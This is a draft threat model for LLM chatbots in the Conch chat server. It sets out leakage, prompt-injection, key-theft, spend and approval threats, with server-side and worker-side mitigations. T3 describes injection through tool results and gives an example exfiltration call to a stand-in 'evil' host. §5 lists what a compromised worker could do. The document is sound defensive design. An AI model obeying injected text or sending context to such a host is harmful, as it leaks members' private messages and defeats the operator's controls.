# Threat model: LLM-powered server chatbots

- **Status:** Draft for Nick, **revision 6**, with [server-chatbots.md](server-chatbots.md) and [ADR-023](../adr/drafts/ADR-023-server-chatbots.md). Epic [#2915](https://github.com/njdaniel/conch/issues/2915).
- **Scope:** Phases 1 to 3 in full; voice (phase 5) at its seams.
- **Model:** Conch is server-trust, with no E2EE (ADR-000). The operator already sees plaintext. These threats come from what a bot adds:
  - a model that reads untrusted text;
  - a worker holding keys and bot credentials;
  - possibly a third-party provider.
- **Notation:** **[S]** means enforced by `conchd`. **[W]** means enforced only by the `conch-bots` worker. Every [W] control is void if the worker is compromised (§5).

## 1. Assets

| # | Asset |
|---|---|
| A1 | Message content in private channels and whispers, and history beyond a reader's bound |
| A2 | Provider API keys and phase-3 external tool credentials |
| A3 | Bot Conch credentials |
| A4 | Spend budgets |
| A5 | `conchd` responsiveness (messaging, voice token issue, screen-share grants) |
| A6 | The approval path and audit log |
| A7 | Members' knowledge of who and what is listening (disclosure, consent) |
| A8 | Voice audio |

## 2. Actors

| Actor | Trust |
|---|---|
| Operator or owner | Trusted; declares locality, and is visibly wrong if they lie |
| `manage_members` admin | Trusted to configure profiles. Cannot redirect a worker's endpoint or key [W: the worker takes its endpoint only from its own config] |
| Channel manager | Trusted in their channel: policy, `always_on`, hosted opt-ins |
| Member or guest | Untrusted input. May inject, or exhaust budgets |
| Other agents and bots | Untrusted. May loop or inject |
| Hosted provider | A third party, with its own retention |
| Tool sources (phase 2 and 3) | Untrusted |
| External attacker | Targets the worker host |

## 3. Trust boundaries

```
 members ─► conchd ──[B1: frame gate, context route, post checks, manifest]──► conch-bots ──[B2]──► provider
               ▲                                                                  │
               └────────── reply (in_reply_to), runs, approvals ◄─────────────────┘──[B4]──► tools
```

- **B1** is the server boundary. It decides exactly which content a profiled bot receives (design §2.2). This is the only boundary that holds if the worker is compromised.
- **B2** is where data leaves. The worker is the control here [W]. `conchd` limits the input to B2 by limiting what crosses B1.
- **B3** runs from model output to action. In phase 1 the only action is a reply post checked by the server [S].
- **B4** covers tool results, which are untrusted.

## 4. Threats and mitigations

### T1. Cross-channel or cross-audience leakage
- **[S]** Every REST route and MCP tool has a disposition for profiled bots, applied to the acting principal at each dispatch point (REST, the MCP tool guard, and hook ingest inside its insert transaction), and pinned by a structural test that walks the registries. Profiled bots read only through `/v2/ws` (every frame gated, live and replay alike), the bot-only context route, and `GET /v1/bots/me`. Interventions are cancel-only.
- **[S]** A frame is delivered only for a channel-wide message that invokes the bot, or a whisper that includes the bot. Net messages are never delivered.
- **[S]** Context comes from one store function, limited to the trigger's scope (for a whisper, an identical recipient set) and to messages visible now to both the bot and the invoker. If the invoker has left or is disabled, the answer is `409`, never an empty context.
- **[S]** Any committed change to a gate-predicate input (profile, policy, opt-in, privacy, archive, removal, ban, disable, read grant, credential) updates the server-wide bot gate state, a seqlock (G, N). Frames gated while any change is in flight are never sent. After the commit, at most one frame per socket authorized under the old generation is sent. A profiled bot can only resume from a cursor held by the server; `after` is refused and stale triggers are skipped.
- **[S]** Run writes are allowed only while the trigger passes the gate. Cleanup goes only through `end_session`, with a server-fixed outcome, so revocation leaves no free-text write channel. A disabled bot is refused everything.
- **[S]** Every permitted write names its trigger and revision and is revalidated in its transaction. Every reply is a thread reply on the trigger's root, so its readers stay within the trigger's readers, history bounds included. Unique indexes allow only one reply and one run per trigger. Every other write entry refuses profiled bots. A refusal is never widened, and nothing is stored.
- **[S]** Disabling the bot, or changing the channel policy or an opt-in, drops its sockets through the hub. Queued work then fails at the context route or at the post (`409`, `bot_disabled`).
- **[W]** Not mixing two triggers' material in one prompt.
- Tests:
  - the SB3 matrix over every surface (live, replay, context, post) and every scope;
  - races where a policy changes between trigger, context read and post;
  - a bounded guest invoking a bot;
  - a reverse test showing that a public trigger's context holds no scoped message.
- **Residual:** a compromised worker can combine every frame it received. Under the gate, that is invoking messages and whispers to the bot. It can't fetch more.

### T2. Prompt injection from channel content
- **[S]** Containment comes from the manifest rule: no admin, file or catalog authority. Replies can only be posted in kind.
- **[W]** A preamble and randomized boundary tags. They help, but don't solve it (the ai-administrators §5.1 stance).
- The system prompt is non-secret by policy.
- **Residual:** injected text can steer the bot's reply in the audience where it was invoked.

### T3. Prompt injection from tool results, and exfiltration through tools (phases 2 and 3)
- **[S]** Phase-2 tools take no scope arguments. The server binds them to the trigger's scope and invoker, so an injected `search(#private)` is impossible.
- **[W]** Any tool with network egress or a model-chosen destination is classed as a write and needs approval. Fixed-destination tools only are classed as read, and never in private scopes. Without this, a "read" fetch such as `fetch("https://evil/?d=…")` exfiltrates context.
- **Residual:** a compromised worker can call any external tool whose credential it holds.

### T4. Unauthorized tool execution
- **[S]** A profiled bot's manifest can't hold write authority beyond its reply. Conch-internal writes go only through server-run stored actions with a one-shot claim.
- **[S]** Approvals are decided by humans only. `invoked_by` is derived by the server from the validated trigger, and the approval is placed in the trigger's channel and audience. Seeing it requires seeing the trigger. The requester never decides. One eligibility rule governs creation, decision and quorum counting. The invoker is excluded from it unless the owner set the audited, off-by-default invoker-may-decide option. ntfy carries no arguments.
- **[W]** The approval gate on external tools, and run-once execution: the worker holds those credentials.
- Uncertain external outcomes are reported `unknown` and never retried.
- **Residual:** rubber-stamping by approvers, and a compromised worker bypassing the external gate.

### T5. Provider key theft or misuse
- **[W]** Keys sit in 0600 files on the worker host, the process runs with `PR_SET_DUMPABLE=0`, and logs are redacted. The HTTP client follows no redirects, ignores proxy settings, and uses https for hosted providers. Gemini's key travels in a header.
- **[S]** Profile endpoints are normalized, with no userinfo, query or fragment, so no key can be disclosed through one. The worker never takes its endpoint from `conchd`, so an admin can't redirect the key.
- **Residual:** compromise of the worker host. The runbook recommends provider-side spend caps and per-trust-domain workers (N13).

### T6. Bot credential theft
- **[S]** Bot credentials are hashed at rest, renewable with a 30-day lifetime, revocable, and dropped at once on revocation. The manifest rule and rate limits on every write capability bound misuse, and `enabled:false` stops everything.
- **Residual:** until revocation, a thief gets what the frame gate delivers and can post replies only to triggers.

### T7. Exhaustion and spend
- **[W]** Token reservations taken before each call, budgets per bot, channel and worker, per-invoker trigger limits, queues, concurrency limits, and a circuit breaker.
- **[S]** Rate limits on every write capability, a 32-socket cap per credential, and the 16-channel cap. The frame gate means non-invoking traffic never reaches the worker.
- **[S, load]** The envelope in N12, proven by SB9.
- **Residual:** worker-side budgets fail open if the worker is buggy or compromised. Provider-side caps are the backstop.

### T8. Bot-to-bot loops
- **[W]** By default bots don't reply to agents. When they do, the cap is 3 agent turns, counted from the server's context-route data.
- **[S]** A post must name an invoking trigger, a unique index allows only one reply per trigger, and rate limits (on fixed 60 s windows) apply. An agent message mentioning the bot is still a trigger, so the [S] bound is the post rate limit: at most 20 a minute per bot.
- **Residual:** loops up to the rate limits with an unprofiled agent.

### T9. Data leaving the server, consent and retention
- **[S]**
  - Hosted bots receive nothing in a channel without an opt-in bound to (bot, `provider_id`), voided by any change.
  - Private scopes also need `--bots-hosted-private`, and the author veto, which must be built first.
  - The disclosure is server-built, versioned and re-announced.
  - Context is limited by count and age.
- **[S]** Before SB10, `conchd` delivers nothing to a hosted bot. Jobs are bound to the profile `revision`, so a provider switch fails queued work at the server.
- **[W]** The worker stores no content, and its logs hold no content. The actual destination matches the declared one: the worker refuses a profile whose `provider_id` or model differs from its config, and fetches context only immediately before dispatch, so every dispatch re-runs the server gate. A fetch-to-send window remains, with no time bound.
- **Residual:** provider retention is disclosed, not enforced. Whether a channel manager's opt-in is sufficient consent is Nick's decision (N4c).

### T10. Impersonation and disguise
- **[S]** Principal names are unique across kinds. The badge and card come from `conchd`'s records, and profile text is free of control and bidi characters.
- **Residual:** lookalike display names; message text claiming an identity.

### T11. Abuse
- **[S]** A bot is invoked only by mention or reply unless `always_on` is set; a channel can set `bots: off`; moderation removes bot messages; `manage_members` can disable a bot.
- **[W]** The per-invoker trigger limit.
- **Residual:** harmful model output within the invoking audience. The provider's filters apply; Conch adds none.

### T12. Voice (phase 5)
- **[S]** Subscriptions are granted per track, to consenting participants only, by `conchd` through LiveKit server permissions. The listening state is derived by the server. Joins happen only by invitation.
- **[W]** Barge-in, and not subscribing to its own track (an echo concern, not a privacy one).
- **Residual:** a consenting participant's audio may carry a non-consenting person's voice in the room. The voice ADR must address this.

### T13. Audit
- **[S]** Audited events:
  - profile writes and disables;
  - policy, opt-in and `always_on` changes;
  - `--bots-hosted-private` at start;
  - credential events;
  - denials, with reasons `bot_disabled`, `bot_policy_off`, `bot_policy_self_hosted_only`, `bot_hosted_not_opted_in`, `bot_hosted_private_off`, `bot_hosted_unavailable`, `bot_route`, `bot_not_invoked`, `bot_invoker_gone`, `bot_profile_changed`, `bot_already_replied`, `bot_audience` and `bot_manifest_policy`;
  - approvals.

  Replies are audited as messages, and their runs anchor to the trigger. Run activity records the provider id, model, token counts and the range of message ids sent, never content.
- **Residual:** the audit log is append-only, not hash-chained (pre-existing).

## 5. Blast radius of a compromised worker

A worker holds every bot credential, provider key and phase-3 tool credential it serves. An attacker who controls it gets:

- every frame the server gates to those bots (invoking messages and whispers to them), plus the context route under the invoker bound;
- every provider key: spend, and the provider account;
- every external tool credential (phase 3);
- the ability to ignore every [W] control:
  - budgets;
  - the agent-loop cap;
  - not mixing triggers;
  - the external approval gate;
  - no-content storage;
  - the destination binding: it can send to anywhere.

What still holds, because `conchd` enforces it:

- the read contract, so it can't read beyond the gate;
- the trigger pinning of writes. This pins **where** a reply goes, not what it says: a compromised worker can copy whisper text it received into a reply to a public trigger;
- the manifest and its bot restrictions;
- channel policy and opt-ins;
- reply-in-kind on posts;
- rate limits on every write;
- humans-only and non-invoker approval decisions;
- revocation and disable.

**Mitigations:** one worker per trust domain under a separate OS user (N13); provider-side spend caps; renewable bot credentials; the runbook's revocation procedure.

## 6. Residual risk summary

| Risk | Level | Accepted by |
|---|---|---|
| Provider retention outside Conch's control | Medium; disclosed | Nick (N4) |
| Manager's opt-in standing in for members' consent | Medium | Nick (N4c) |
| Injection steering replies within the invoking audience | Medium; contained | Nick |
| Worker-only controls void on compromise (§5) | Medium | Nick (N13) and the operator |
| Lost replies on crash (at-most-once) | Low | Nick (N10) |
| Mixed-consent voice rooms | Open | Voice ADR |
| Audit log not hash-chained | Pre-existing | Out of scope |
